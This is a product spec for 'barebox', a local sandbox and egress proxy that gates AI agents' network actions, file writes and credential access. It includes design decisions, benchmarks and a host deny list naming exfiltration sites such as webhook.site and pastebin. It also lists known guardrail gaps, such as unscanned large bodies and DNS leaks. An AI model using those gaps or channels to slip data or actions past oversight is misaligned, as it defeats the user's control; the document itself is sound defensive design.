---
title: barebox PRD
description: The current barebox spec. Problem and goal, how the rwx gate and modes work, signed-off decisions, the M8-M16 build order, the post-hackathon feedback items, and known gaps.
---

# barebox PRD

barebox (CLI `sbx`) is a lightweight local sandbox for AI agents (docs/archive/agent-sandbox-prd.md:9-26). It was built for a hackathon that is now over; the product goes on (docs/archive/agent-sandbox-prd.md:39-41, 713-715).

## 1. Problem and goal

Agents need real access to be useful: shell, files, network. Developers today pick one of two bad options (docs/archive/agent-sandbox-prd.md:13-16).

- Approve everything. People stop reading the prompts, or switch them off.
- Heavy isolation. Docker or a VM: images, a daemon, root, and no installed toolchain. Most people skip it.

The risk is not spread evenly. Reads are mostly harmless. File writes can be fixed. Only a few actions can't be undone: paying, sending, publishing, pushing (docs/archive/agent-sandbox-prd.md:18).

Existing lightweight sandboxes, such as Anthropic's sandbox-runtime (srt), block well but cost about 100 MB per sandbox. Each one starts its own proxy. That does not scale to many agents on a small machine (docs/archive/agent-sandbox-prd.md:20).

**Goal.** A local sandbox with guardrails and two jobs: damage control (mistakes and prompt-injected agents) and governance (who may do what, with an audit log) (docs/archive/agent-sandbox-prd.md:24).

One line: an agent runs on your machine with your real tools, every write is undoable, and nothing leaves the machine without passing a doorman. You are asked only when something irreversible is about to happen (docs/archive/agent-sandbox-prd.md:26).

**Priorities, in order** (docs/archive/agent-sandbox-prd.md:28-33):
1. Low memory. Primary.
2. Local or a cheap VPS. Never needs a cloud. Zero cost.
3. Many agents per machine. One shared proxy, many thin sandboxes. Not a cluster.
4. Cross-platform. Later.

**First users.** Solo devs and small teams who want control and freedom at zero cost. barebox is free, local and lightweight, and built to connect to many tools. It is not for swarms or thousands of agents (docs/archive/agent-sandbox-prd.md:35-37).

**Is** a strong guardrail against mistakes and prompt-injected agents. No root, no daemon, no image (docs/archive/agent-sandbox-prd.md:45).

**Isn't** a security boundary against a determined attacker. The kernel is shared, so a kernel exploit escapes. Use a VM for that (docs/archive/agent-sandbox-prd.md:46).

## 2. How it works

Three letters, each handled differently. They are the same letters as rwxmap and bareguard (docs/archive/agent-sandbox-prd.md:50-56).

| Letter | Meaning | What the sandbox does | You're asked? |
|---|---|---|---|
| r | reads, changes nothing | lets it through (except locked paths) | never |
| w | changes things, can be set back | records it on an undo layer | once, at the end (review the diff) |
| x | can't be undone: send, pay, publish, push, delete remote | holds it at the door until you decide | at the moment it happens |

The agent works in your house (docs/archive/agent-sandbox-prd.md:58-62):

1. Tracing paper (w). The agent sees the real files. Every change lands on a layer over them. At the end you commit it or roll it back.
2. Locked drawers (r). It reads most things. Some can't be opened: `~/.ssh`, `~/secrets`, browser profiles, password stores.
3. One front door with a doorman (x). The agent has no network of its own. The doorman waves lookups through and holds anything that sends, pays or publishes until you say yes.

### Picture

The agent process (real node, python, git) runs in an unprivileged bwrap sandbox. Files are an overlay: lower is the real project (read only), upper is the per-run layer. Locked paths show an empty tmpfs. The network is none of its own; `socat` inside forwards `127.0.0.1:3128` to a per-agent unix socket, and the connection is the agent's identity. That socket reaches one shared proxy (Node, in-process rwxmap and bareguard): r is forwarded, x is held for the human then forwarded or refused with 403, and a request with no label becomes `http.<METHOD>` and the rwx file gives its letter (docs/archive/agent-sandbox-prd.md:66-82).

### The doorman's x-rules, strongest first

The proxy sees requests, not intent, and sites use `POST` for both searching and paying. So `GET = r, POST = x` is too crude (docs/archive/agent-sandbox-prd.md:86).

1. **Card data in the body: the floor.** Any 13-19 digit number that passes Luhn, or a CVV/expiry field, sets a `cardLike` mark. It asks in every mode, `trust` included. Nothing is denied because of a card. Bodies over 64 KB are not checked (known gap) (docs/archive/agent-sandbox-prd.md:88).
2. **Payment destinations: the floor.** The paths `/checkout`, `/payment`, `/orders`, `/purchase` set a payment-path mark that asks in every mode, and so does any write to a payment or send domain you list under `floor` in the config (M11, Nov 29; barebox ships no built-in domains) (docs/archive/agent-sandbox-prd.md:89).
3. **Known APIs: rwxmap labels.** For example, search = r, create order = x (docs/archive/agent-sandbox-prd.md:90).
4. **Everything else.** `GET`/`HEAD` = r. Any other method without a label = x (bareguard's rule: "unsure? tag it x"). The request goes to the gate as `http.<METHOD>` (docs/archive/agent-sandbox-prd.md:91).

Rules 3-4 give the letter. Rules 1-2 are the floor and hold in every mode. The idea note's "personal data leaving" rule is out of scope (docs/archive/agent-sandbox-prd.md:93).

### Modes (decided Oct 27)

One flag, three values, read like `chmod`. The mode decides only what happens to each letter (docs/archive/agent-sandbox-prd.md:95-97).

| Mode | r | w | x | Floor (card, payment) | Closest Claude Code mode |
|---|---|---|---|---|---|
| `ask` | pass | ask | ask | ask | default |
| `auto` (default) | pass | pass | ask | ask | acceptEdits |
| `trust` | pass | pass | pass, logged | ask | bypassPermissions |

(docs/archive/agent-sandbox-prd.md:99-103)

- Why rwx, not tool types: barebox sees only HTTP requests, so it classifies by consequence (can this be undone?). That is the vocabulary bareguard and rwxmap already use (docs/archive/agent-sandbox-prd.md:105).
- File writes are not in this table. They land on the overlay in every mode and are reviewed once at the end (`diff`, then `commit` or `rollback`) (docs/archive/agent-sandbox-prd.md:106).
- A read-only mode (Claude Code's `plan`) is a bareguard rwx ceiling of `"r--"`: w and x are denied without asking. It works by passing a gate and is not a fourth built-in mode (docs/archive/agent-sandbox-prd.md:107).

### Capability without custody

The agent never holds the card or API keys. It types a placeholder, and the proxy puts the real value in only after the human approves that request. In v1 this works for request headers only (docs/archive/agent-sandbox-prd.md:111).

## 5. Decisions

Signed off by the user (docs/archive/agent-sandbox-prd.md:292).

| Area | Decision |
|---|---|
| Platforms | Linux first. macOS and Windows (via WSL2, which reuses the Linux build) come after (docs/archive/agent-sandbox-prd.md:296). |
| Stack | Node. bareguard (action gate: allow / ask / deny + audit log) runs in-process in the proxy as the one production dependency. rwxmap is never imported: its labels arrive as bareguard rwx config. mitmproxy (Python) is dropped (docs/archive/agent-sandbox-prd.md:297). |
| Policy engine (Oct 27) | Two gateways, one channel. Default: barebox builds a bareguard `Gate` from the mode. Or pass `gate`: a loop's existing bareguard `Gate`, or any object with the same `check(action)` contract. Matched by shape, never `instanceof` (docs/archive/agent-sandbox-prd.md:298). |
| Ask channel (Oct 27) | One file checkpoint in the runtime dir: `asks/<id>.json` to `answers/<id>.json`. Agents, loops and humans answer it the same way; `sbx pending/approve/deny` is a thin reader/writer over it. The runtime dir is masked from the sandbox, so an agent cannot answer its own ask (docs/archive/agent-sandbox-prd.md:299). |
| Modes (Oct 27) | `ask` / `auto` (default) / `trust`, with the card and payment floor in every mode (docs/archive/agent-sandbox-prd.md:300). |
| Audit (Oct 27) | One JSONL file in bareguard's line shape (`phase`, `decision`, `rule`, `run_id`, `agent`, `ts`), shared with the gate's audit. barebox adds transport lines only. Created `0600`, redacted with bareguard's `secrets` redaction (docs/archive/agent-sandbox-prd.md:301). |
| Suite reuse (Oct 27) | When a bare-suite library's primitive is missing or wrong, the fix goes into that library, not a wrapper here. A temporary adapter is allowed only with an upstream issue link and a condition for deleting it (docs/archive/agent-sandbox-prd.md:302). |
| Walls | Our own thin walls on bubblewrap, not srt (docs/archive/agent-sandbox-prd.md:303). |
| Dropped for v1 | Landlock and custom seccomp. bwrap's isolation is enough for a guardrail. They can return later (docs/archive/agent-sandbox-prd.md:304). |
| Undo layer (Linux) | bwrap overlay. Lower = real project, read-only. Upper = per-run layer. Commands: diff, commit, rollback (docs/archive/agent-sandbox-prd.md:305). |
| Approvals | The M2 POC used a second-terminal CLI over a unix socket. Superseded Oct 27 by the file-checkpoint channel; `sbx pending/approve/deny` keeps its commands. Timeout means deny. Nov 12, user: `sbx run` with a terminal waits until answered; without one (cron, CI, `--json`, stdin or stderr redirected) the default is 180 s, then deny; `--hold` or `holdTimeoutSec` sets either. No web UI (docs/archive/agent-sandbox-prd.md:306). |
| Governance v1 | Single operator, one mode (or one gate) per agent, one audit log (docs/archive/agent-sandbox-prd.md:307). |
| Secrets v1 | Injected in request headers only, after approval. A placeholder sits inside the sandbox. Body placeholder swap (for example `{{CARD}}`) is not v1 (docs/archive/agent-sandbox-prd.md:308). |
| Locked paths (M0) | 21 credential stores; see `LOCKED_PATHS` in `src/launcher.js`. `~/.claude` stays readable until M5 (docs/archive/agent-sandbox-prd.md:310). |
| Browser agents + Jev; localhost | Browsers out of v1; Demo A uses an API. Localhost sockets are blocked entirely by the net namespace (docs/archive/agent-sandbox-prd.md:309, 311). |
| API surface | The `sbx` CLI plus programmatic APIs for spawning sandboxed workflows (docs/archive/agent-sandbox-prd.md:313). |

### Why own walls (option B)

| | srt (measured) | Own walls (measured) |
|---|---|---|
| Memory per sandbox | ~100 MB (Node 82 + socat ~12 + bash ~8) | ~8 MB (socat 4.1 + walls peak ~3.8) |
| Proxy | one per sandbox | one shared |
| 20 agents | ~2 GB | ~234 MB rough sum (~78 MB proxy + 20 x 7.8 MB, rewrite bench) |
| Blocks work | yes | yes |

(docs/archive/agent-sandbox-prd.md:317-323)

Memory is priority 1, and the per-sandbox proxy is the cost. The walls are a launcher of about 50 lines. srt stays as prior art. Ideas borrowed from it: an async per-request filter, credential masking, and `node-forge` for certificates (which must pass the dependency checklist) (docs/archive/agent-sandbox-prd.md:325-329). The cost: barebox owns the walls code and its upkeep (docs/archive/agent-sandbox-prd.md:331).

## 9. Later: build order M8-M16 (decided Nov 10, by dependency)

Goal: as few holes as possible for the same scope (a solo developer or small team, up to 40 agents per proxy, lightweight, quick to spawn). The order is by dependency, like building blocks: a module comes after every block it stands on, and a block several modules share is built once, first, with one owner. Each module runs the usual way: POC on its riskiest assumption, tests shown red then green, full suite 3x, bench, a real `sbx run`. It replaces the earlier Nov 10 ranking and the Nov 5 "(a) goes first" note.

**Base and shared blocks first.** Three pieces are needed by more than one module, so they come before any feature:

| Module | Block | Stands on | Used by |
|---|---|---|---|
| **M8. Upstream bump** (done Nov 10) | bareguard 0.30.0 to 0.34.0, rwxmap 0.8.0 to 0.11.1, read both changelogs first, pinned exactly. Marks, flags and the matcher all live upstream, so every later test runs on the final versions. Result: `Gate` and the rwxmap matcher are byte-identical to the old pins, so no letter or decision moves; label builds pass `--engine mechanical` (never fetches the rwxlite model). Suite 587/587 3x, bench 206 MB at 40 agents (main 205-207), real `sbx run` checked. | nothing | everything |
| **M9. Endpoint and host lists** | One owner for "which requests match a list": exact endpoints (host + method + path, the way the built-in model endpoints are matched today in `src/policy.js`, through rwxmap's matcher) and host patterns with `*.domain`. Lists load from the one config file. Reuse check first: rwxmap's matcher for endpoints, bareguard's `net` domain matching for host patterns, before writing new code. | M8 | M11 (send and payment endpoints), M12 (model endpoints), M14 (hosts allow and deny) |
| **M9 decisions (Nov 10, user)** | Scope: the block plus today's built-in model endpoints moved onto it as its first user; no new config keys in M9, each later module adds its own list. Host patterns: `*.github.com` matches subdomains only, never the bare `github.com` (bareguard `matchAny` semantics); list the bare domain separately. Endpoint form: one string `"METHOD host/path"`, `{name}` for one path segment, otherwise exact, e.g. `"POST gmail.googleapis.com/gmail/v1/users/{userId}/messages/send"`. POC (real shell): a config list becomes plain rwxmap sidecar objects (`servers` plus `rows`) for `matcherFrom`, no files; templates, query, trailing slash, `.` segments, host case and `:443` match; path case and `%2F` do not (correct). A trailing-dot host (`api.anthropic.com.`) misses every list and today's model keys: M9 strips it once for every list. Cost found: since rwxmap 0.11.1 every request that matches no label pays the v4 classifier inside `match()` (POST about 64 to 222 µs, GET 12 to 35 µs per call, A/B twice) for a letter barebox discards. rwxmap has no key-only `match()` (rwx session, Nov 10: its user decides, not planned yet); `requestKey` is public via `rwxmap/discover`, so lists check the host first and build keys with it. | M8 | M11, M12, M14 |
| **M10. Body view** | Inside the existing 64 KB working slot: decode `gzip`/`deflate` bodies. One owner; the card scan and the ask preview read it. Reading named fields from JSON and form bodies (`get(path)`) moved to M11, its first user. | M8 | M11 (recipient, amount and currency in the question) |
| **M10 decisions (Nov 11, user)** | Encodings: `gzip` and `deflate` (stdlib zlib), decoded **one at a time** through a single queue for the whole proxy; `br` and zstd are not decoded (marked "encoded, not read"), backlog. Why a queue: compressed request bodies are rare (Claude Code, AI SDKs, curl, fetch and the M11 mail and payment clients send plain bodies; mainly telemetry and log shippers compress), so a queue bounds the worst case at one decoder for almost no wait (a worst-case bomb decodes in about 9 ms, 40 queued about 0.4 s). Cap: decode at most 64 KB of output and mark the view `truncated`; zlib `maxOutputLength` throws `ERR_BUFFER_TOO_LARGE` rather than truncating (checked, Node 22.22.2), so the view stops a streaming inflate itself. A body that will not decode is treated like a raw body over 64 KB today (letter and mode decide, a known gap); M10 changes no decision itself, M11 may ask on `truncated` or undecodable. Fields (moved to M11, see below): one `get(path)` with dotted paths and array indexes (`personalizations.0.to.0.email`) plus form keys as sent (`metadata[x]`); M11 picks the paths. Content types: JSON (`application/json`, `+json`) and `application/x-www-form-urlencoded`. `multipart/form-data` is out: it mainly serves Mailgun (attachment cases exceed 64 KB anyway), a listed send endpoint asks without it, and it is added in M11 only if Mailgun makes the send list sized per a1. Card scan: the whole decoded text, not only fields. Ask preview: built from the decoded view. Out of scope: M11 marks and floor questions, bodies over 64 KB, Gmail's base64url MIME `raw` (M11), new config keys. POC 1 (Nov 11, standalone, scratchpad `m10poc/`): the 64 KB stop works on every encoding (bombs of 62 KB gzip to 64 MB, 46 KB br to 256 MB stop at exactly 65536 B in 1.5 to 9 ms), no leak over 10000 decodes, event-loop p99 under 12 ms, a plain 4 KB JSON decode plus one `get` 7.75 µs, view 54 lines; `destroy()` is what bounds a bomb (without it 40 decodes reach 1.6 GB). Failed its own gate of VmHWM +10 MB at 40 concurrent decodes: gzip +54, deflate +57, br +197 MB (rerun by the orchestrator). Partly harness: a no-decode loop costs +8 MB and V8 young-gen growth about 20 MB (with `--max-semi-space-size=1`, the CLI's flag, gzip fell to +22 MB). br is a real per-decoder cost the sender sets (window up to 16 MB); one at a time it still peaked at +34 MB, so br is dropped. Go/no-go now (POC 2): the production-path bench (`scripts/bench-agents.mjs`) with 40 agents all sending gzip bombs, queued decode, A/B against main, worst case at 40 agents within 245 MB. POC 2 result (Nov 11, real shell, 3 rounds alternating, load 1.2 to 4.7, every hold and filler body a 62 KB gzip bomb): worst case at 40 agents main 204.3/208.6/208.7, queued decode 237.6/229.6/228.1, unqueued 230.2/233.9/232.7 MB; all under 245, so decoding passes the gate, at about +20 to 30 MB over main in this all-bomb case. The red run did not go red: unqueued is no worse than queued, so the queue is not what bounds memory in the proxy (the cost is there with one decoder at a time; cause not measured). Build result (Nov 11): the first build kept every held body in memory (the view sat in the long-lived async request handler, which stays suspended while a request is held; caught by `test/bodies.test.mjs` 'held bodies are not kept in memory', 3/3 suites); fixed by scanning in its own function `scanBody`, like `readWorkBody`. The POC 2 copy had the same shape, so its +20 to 30 MB was this retention, not decoding: after the fix the same all-bomb bench gives main 210.9/210.2/207.0 and M10 208.2/208.0/206.2 MB at 40 agents (3 rounds alternating), decoding costs nothing measurable; suite 625/625 3x, 0 skip. Kept anyway (user, Nov 11): the queue stays as cheap insurance on CPU when many bombs arrive at once. Undecodable and `br` bodies are card-scanned as sent, as today, so a plain body with a false `Content-Encoding: gzip` is still scanned. Self-review (Nov 11) found broken gzip/deflate bodies dodged the scan (cut trailer, raw deflate sent as `deflate`, output before an error discarded); fixed: output decoded before an error is kept and scanned with the raw bytes, and `deflate` retries once as raw inflate inside the same queued task. A gzip member followed by garbage stays a known gap (section 10). Second self-review (Nov 11) found that fix let a plain JSON body labelled `deflate` dodge the scan (raw inflate "decodes" it to 1 byte); redesigned instead of patched again (user): **the raw bytes as sent are always scanned, and any decoded output is scanned as well** (one card scanner per buffer, nothing joined), so no decode outcome checks a body less than main did. Third self-review (Nov 11): the raw-inflate retry also made the ask preview of such a body one junk byte; the retry was removed (user, via `/refactor`), since it caused both findings. A genuine raw-deflate body sent as `deflate` is no longer decoded (section 10). Fields moved to M11 (user, Nov 11, via `/refactor` of the self-review nit): `get(path)` had no caller, so it was removed from M10 and is built with M11, its first user. | M8 | M11 |

**Then the features, each on its blocks:**

| Module | What | Stands on | Closes |
|---|---|---|---|
| **M11. Pay and send always ask** (built on branch m11, Nov 29; the decisions rows below supersede this scope: no `sendLike` mark, no built-in lists, no `get(path)` reader) | The floor gains your own domains: `floor.pay` and `floor.send` in the config, a write to a listed host or `*.domain` (or one listed `"METHOD host/path"`) asks in every mode (a1, a2); a floor question names recipient, amount and currency found in the body by common field names (a3, `src/effect.js`); proof per a4. | M9, M10 | Emails and messages free in `trust`; payment hosts off the four path fragments; floor gaps of section 10. |
| **M11 decisions (Nov 29, user, round 1)** | Host match: build the `*.domain` host pattern in `src/lists.js` (M9 semantics: subdomains only, never the bare domain), needed for Amazon SES (`email.<region>.amazonaws.com`) and Adyen live (`<prefix>-checkout-live.adyenpayments.com`); M14 reuses it. Payment hosts: only writes ask in every mode (any method other than GET/HEAD, any path); reads keep their letter and mode. Config: add only; a user can add send endpoints and payment hosts in the one config file, never remove a built-in (the floor is never allowed away). Scope: email and messaging only (SendGrid, Mailgun, Postmark, SES, Resend, Gmail, Graph sendMail, Slack, Discord, Twilio, Telegram); GitHub, Notion and Linear writes stay `x`. Facts checked: the a1 list is about 40 entries. | M9, M10 | |
| **M11 decisions (Nov 29, user, round 2)** | SES v1: match `POST /` on `email.`-prefixed `*.amazonaws.com` hosts and ask only when the form body's `Action` is `SendEmail`, `SendRawEmail`, `SendTemplatedEmail` or `SendBulkTemplatedEmail` (the M11 field reader); the POC first checks which protocol today's AWS SDK sends. Unreadable effect (body over 64 KB, multipart, undecoded encoding, unknown vendor shape): still ask, and the question says which field was not read and why; never deny for it. POC go/no-go, all four: (1) built-in lists 60 entries or fewer; (2) every entry matched by a real request shape from vendor docs or an SDK; (3) a real Claude Code `sbx run` plus Demo A and Demo B give zero floor asks on non-send traffic; (4) a lookup for a host on no list costs 5 µs or less, measured. Out of scope for M11: bodies over 64 KB (the question says so), multipart bodies, SMTP and other non-HTTP traffic (already denied), GraphQL send mutations, unknown webhook hosts. | M9, M10 | |
| **M11 decisions (Nov 29, user, round 3: hybrid match)** | Two kinds of list entry, simple over clever. Host-level (any write, meaning any method other than GET/HEAD, on any path, asks in every mode) for payment hosts and single-purpose send hosts, where nearly every write is a send: SendGrid, Postmark, Resend, Mailgun, `hooks.slack.com`; written as a host or `*.domain`, so a send endpoint a vendor adds later is caught without a list update. Exact endpoints (`"METHOD host/path"`) only for sends on shared hosts, where sends are one write among many: Gmail, Microsoft Graph, SES, Slack's API, Discord, Twilio, Telegram. Why: host-level on a shared host would ask on every write in every mode (all of Microsoft 365 on `graph.microsoft.com`, every AWS write on `*.amazonaws.com`) and fail POC gate 3. | M9, M10 | |
| **M11 decisions (Nov 29, user, round 4: your domains, not our list; supersedes the built-in send and payment lists, the SES v1 body check and POC gates 1-2 of rounds 1-3)** | barebox does not maintain an exhaustive provider list. The user names their own payment and email/chat domains in the one config file (`floor.pay`, `floor.send`), and barebox promises to treat what is listed well: any write (method other than GET/HEAD) to a listed domain asks in every mode, `trust` included; reads keep their letter and mode; an entry is a host or `*.domain` (subdomains only), or an exact `"METHOD host/path"` for a send on a shared host (Gmail, Graph) so other writes there stay `x`; a listed domain can never be loosened by a mode or an allow; the question names recipient, amount and currency found in the body by common field names (generic, no per-vendor map), else says which was not read and why. Kept from before: the card scan and the four payment path fragments stay on for every request (they need no list). Built-in entries: zero (Nov 29, user): barebox promises only what the user listed; the README shows a sample `floor` to copy; a fresh install has no send or payment-host floor until configured, the card scan and path fragments still apply. POC riskiest assumption: common field names find recipient, amount and currency in real provider bodies (about 10 providers' real shapes); gates kept: zero false floor asks in a real Claude Code run and Demo A/B with a sample `floor`, and a lookup for a host on no list costs 5 µs or less, measured. | M9, M10 | |
| **M11 POC result and decisions (Nov 29)** | POC (scratchpad `m11poc/`, brief `docs/logs/m11-poc-brief.md`), rerun by the orchestrator in a real shell. Field finder: GO. Recipient or amount found for 9 of 11 real vendor bodies (Stripe, PayPal, Adyen, Square, SendGrid, Postmark, Resend, Twilio, Slack); no shown value ever hides a true one; the decoy test (a fake top-level `to`) is red against a first-match finder and green against every-match. Mailgun (`multipart/form-data`) and Gmail (recipient inside base64 MIME `raw`) are not read, which the design covers: ask and say why. Display (user): show every match labelled by its field path, shallowest first, up to 5 then `+N more`; no vendor rules. Matcher: bareguard `matchAny` costs about 20 µs per POST to a host on no list (it compiles a RegExp per glob per call) against the 5 µs gate; an exact-host Set plus label-suffix walk costs about 3 µs. Recheck (Nov 29, 09:48-09:53Z, load 9 rising to 28, noisy), round 1: POST miss matchAny 29.0 µs vs Set 6.5 µs; GET miss 3.7 vs 4.0 µs, so the Set version's remaining cost is the POC re-parsing the URL (`new URL`, twice inside `endpointList`), not matching. Build rule: the floor takes the proxy's already-parsed hostname and calls the endpoint matcher only for endpoint entries; the 5 µs gate is measured that way on a quiet machine. bareguard `hostMatcher` (guard session, pinned commit b41d7ce, not yet released, likely 0.38.0): green for barebox on Nov 29 (23 acceptance checks through the root export, red 4/23 against a wrong matcher; bench with a parsed hostname, 9 patterns, load about 4: miss 362-494 ns, hit 241-396 ns, against matchAny about 16-17 µs per miss), so the gate passes. Decided (user): fix it in bareguard, a precompiled host-pattern matcher released and pinned, one owner for `*.domain` across the suite, M14 included. Gate 3 (zero false asks in real runs) was vacuous: Demo A and B audits hit only httpbin.org, so the replay gave 0 hits trivially, and with zero built-ins a false ask can only come from a listed domain. Replaced (user) by the structural matcher checks the POC passes: bare domain and lookalike (`evilpaypal.com`) miss, GET and HEAD skip host entries, a trailing dot is handled; the real Claude Code run stays in the pre-release real-agent check. | M9, M10 | |
| **M11 effect list and endpoint spelling (decided Nov 29, user, after self-review)** | (1) One limit, `LIST_MAX = 5`, owned by `src/effect.js`: each kind keeps at most 6 matches; up to 5 are all listed, more than 5 lists none ("more than 5 fields"); this replaces "up to 5 then `+N more`" above, since a first-N list could hide the real recipient behind decoys. (2) Paths are cut at 200 characters like values, so a deep body stays bounded. (3) The floor, not `endpointList` (M9 and the model list stay exact), matches the request path per segment without `;params`, with unreserved `%XX` decoded and lowercased; entries are lowercased the same way and the question and audit show the entry as the user wrote it. | M9, M10 | |
| **M12. Model calls need the run's key** | A model endpoint passes free only with the run's own secret placeholder, else `x`. | M9 | Model APIs as an open channel with any key, an attacker's included, in every mode. |
| **Small release decisions (Nov 30, user)** | M12: a model call carrying the run's own secret placeholder is free. Any other key (e.g. Claude Code's own OAuth sign-in) asks once per new key in `ask` and `auto`; the question shows the key's last 4 characters; "allow for this run" remembers that key by hash, in memory, for this run only; a second different key asks again; nothing is stored, no revoke command and no config key: a run is the unit, a new run starts clean (user: stored approvals get overlooked and surprise, and per run is lighter); `trust` lets it through (follows the mode, like M14's first-contact ask). Upgrade item: any request with an `Upgrade` header (WebSocket, h2c) gets an immediate `403 denied: upgrade` in every mode, to every host, never dialed; CONNECT inside a tunnel the same once probed. Out of scope: WebSocket support (refused, known gap), key checks on `localLlm` servers (stay free), a placeholder for the agent's own sign-in (`~/.claude` stays a known gap), fix-ledger items (wait for `/refactor` after M14). | M9 | |
| **Risk-map follow-ups (Nov 30, user)** | From the cross-suite risk map (bareguard docs/wiki/agent-risk-map.md, barebox rows from code and tests on m12), under the rule "do it only if clean, simple and it closes about 80% of the risk; prefer an allowlist to a patch". (1) Host check before DNS: M14 as planned (deny list before DNS in every mode, first-contact ask in `ask`/`auto`); it closes the DNS leak, query data, redirects and bodies to hosts you never chose; `trust` and data to a host you allowed stay open. (2) Resource limits (CPU, memory, process count): a short POC after M14. Riskiest assumption: one mechanism works on a laptop and a plain VPS (RLIMIT_AS breaks V8; RLIMIT_NPROC counts every process of the uid; `systemd-run --user --scope` needs a user session with delegation). (3) Read-allowlist mounts (only the project and listed paths instead of $HOME with masks): not taken; it breaks "the agent uses your installed tools" (~/.claude, ~/.local/bin, the node install, git config, toolchains under $HOME). Unlisted secret files and unix sockets under $HOME stay known gaps (section 10). | M14 | |
| **M13. Decide before resolve** (merged into M14 and mostly dropped, plan Nov 29) | DNS only after the gate decides; for CONNECT, after the first request in the tunnel is decided (b1). Proxy socket code, the riskiest change in the list. | M8 | Data in a hostname leaking even when the request is denied, in every mode. |
| **M14. Hosts allow and deny, first-contact ask** (slimmed, plan Nov 29) | The M14 design below (b3, b4, and b1 as host check before DNS): `deny` before DNS in every mode, `allow` skips the first-contact ask, a host on neither list asks with allow for this run / deny. No "allow always": at the end of the run `sbx` prints the line to paste into `hosts.allow`, so the user stays the only writer of config. No default allow list. | M9 | Data in a GET to a host you never chose, in every mode. |
| **M15. URL data check** (dropped Nov 29, see the plan row) | A long query or path, or a long base64/hex run, asks in every mode (b2). Thresholds sized from real traffic with M14 in place. | M14 | Bulk data in a GET to a host you did allow. A backstop for M14. |
| **M16. Letter accuracy** (removed as a barebox module Nov 29, see the plan row) | rwxlite as the classifier; see "M16 open question" below. | M8 | Wrong letters for APIs without a label. Does not close a leak. |
| **Plan after M11 (Nov 29, user)** | Goal: a lightweight sandbox with three modes, fast spawn for solo devs and small teams, light on memory, focused on emails and payments, tight when it does not know, paired with rwxmap for APIs. (1) Order: after M11, a small release with the "next small item" (protocol upgrades and CONNECT inside a tunnel get an immediate 403) plus M12; both small. Then M14 slimmed, the last real build. (2) M13 is merged into M14 and mostly dropped. `handleConnect` calls `checkUpstream(host, ...)` (m11 f9af01d), which resolves DNS at CONNECT time before any gate decision. If M14's host decision (deny list, first-contact ask) runs on the host name before `checkUpstream`, no hostname of an unchosen host reaches DNS, and an allowed host resolving early leaks nothing new. So the deferred-DNS socket rework (wait for the first inner request) is not needed. The plain-http path (`handleRequest`) needs the same host-check-first order; the M14 POC confirms it first. (3) M14 slimmed: deny before DNS in every mode; first-contact ask for a host on neither list (`ask` and `auto`; `trust` skips it); model endpoints and secret-bound hosts exempt; floor and `x` never remembered; no default allow list; "allow always" cut because it made the proxy a second writer of the one config file; ask answers are allow for this run, deny. (4) M15 dropped: it only backs up M14 for hosts the user already allowed, and its guessed threshold asks in every mode, `trust` included, so signed S3 links, OAuth redirects and cursors would raise false asks. It becomes a known gap (section 10). (5) M16 removed as a barebox module: rwxlite reaches barebox through rwxmap (former option a) as an ordinary pin bump like M8, whenever rwxmap ships it. Option b (call rwxlite directly, drop rwxmap) is dropped: it breaks the runtime dependency rule (bareguard and rwxmap only). Each item gets its own spec and interview when its turn comes. | M11 | |

Not ordered, any time: b5, the README sentence on what is not covered yet (docs only). Next small item (Nov 20, user): protocol upgrades and CONNECT inside a tunnel get an immediate 403. Probe on 458de48: a WebSocket upgrade is gated as an ordinary `r` GET and then hangs with no reply until the agent's own timeout, so no unchecked channel opens, but the agent gets no reason. Fix: refuse both at once and never dial upstream (the rule substrate's egress gateway uses), with a test asserting the exact status and a fast failure; inner CONNECT not yet probed. Fix ledger entry 2026-11-20. Optional backlog, review later (Nov 11, user): `multipart/form-data` text fields in the M10 body view (Mailgun recipient in the M11 question; dropped from M10, see "M10 decisions"). `br` (and zstd) request-body decoding in the M10 body view, should a real client need it: the decoder's window (up to 16 MB, sender-chosen) is the cost, so it would need its own bench (dropped from M10, see "M10 decisions"). After M16 the fix ledger goes through `/refactor`: a Node install dir containing the runtime, `--hold` missing from `sbx run --help` for unattended runs, and the rest.

Why this order (plan Nov 29): the floor (M11) stands only on the two shared blocks, so the must-have pay-and-send ask comes early. Then one small release (the immediate 403 for upgrades and inner CONNECT, plus M12), both small. M14 slimmed is last: it needs no socket rework, because the host check runs before `checkUpstream`. M13 merged into M14, M15 dropped, M16 now an ordinary rwxmap pin bump.

### M14 design (decided Nov 10, user)

- Hosts live in the one config file under `hosts`, Claude-style (docs/archive/agent-sandbox-prd.md:733-740):

```json
"hosts": {
  "allow": ["registry.npmjs.org", "*.github.com", "pypi.org"],
  "deny":  ["*.pastebin.com", "webhook.site"]
}
```

- `deny` is checked before DNS and refuses in every mode. `allow` means the host never gets a first-contact ask and its reads pass. It does not make `x` free: a `POST` to an allowed host keeps its letter and mode. The floor (pay, send, cards) can never be allowed away (docs/archive/agent-sandbox-prd.md:742).
- A host on neither list gets a first-contact ask with two answers (decided Nov 29, user): allow for this run, or deny. There is no "allow always": it would make the proxy a second writer of the one config file. At the end of the run `sbx` prints the line to paste into `hosts.allow`, so the user stays the only writer of config. First-contact ask runs in `ask` and `auto`; `trust` skips it. The config folder is masked inside the sandbox, so the agent can neither read nor write the list (docs/archive/agent-sandbox-prd.md:743).
- With no `hosts` key, the first-contact ask still runs. There is no default allow list beyond the model endpoints and secret-bound hosts, which never ask on first contact (docs/archive/agent-sandbox-prd.md:744).
- Decided (Nov 29, user): no default `hosts.allow` ships (was open, docs/archive/agent-sandbox-prd.md:744).
- Decided (Nov 11, user; still true after the Nov 29 cut of "allow always"): `x` and floor asks never offer "allow always". A floor ask is never remembered, and an `x` ask offers allow once or deny only, so a remembered answer can never turn a send or a payment free (docs/archive/agent-sandbox-prd.md:745).

### M14 decisions (Nov 30, user, interview rounds 1-2)

Facts checked first (m14 at 29becb1): the host decision goes before `checkUpstream` at its three call sites, `forward` (rechecks every request inside a tunnel by its own host), `handleRequest` and `handleConnect`. The sandbox has no network of its own (`--unshare-net`, `src/launcher.js`), so the proxy is the only way out. The TCP door's `tcp` agent carries the same HTTP and CONNECT traffic, so it needs no rule of its own. Host matching reuses `src/lists.js`; parallel asks reuse the M12 `keyAsks` pattern.

- Host identity: an allow covers the exact name (case-insensitive, trailing dot ignored) on any port. Sibling subdomains ask on their own. An IP literal asks like any host and shows the IP. No parent-domain allow (it would need the public-suffix list).
- Scope: "allow for this run" holds for the whole run, for every agent behind the proxy (as M12 keeps an allowed key).
- Deny: a person's deny is kept for the run, so a retrying agent cannot repeat the question; a hold-timeout deny is not kept. Parallel requests to one new host share one ask (at most 16 waiters per agent, as M12).
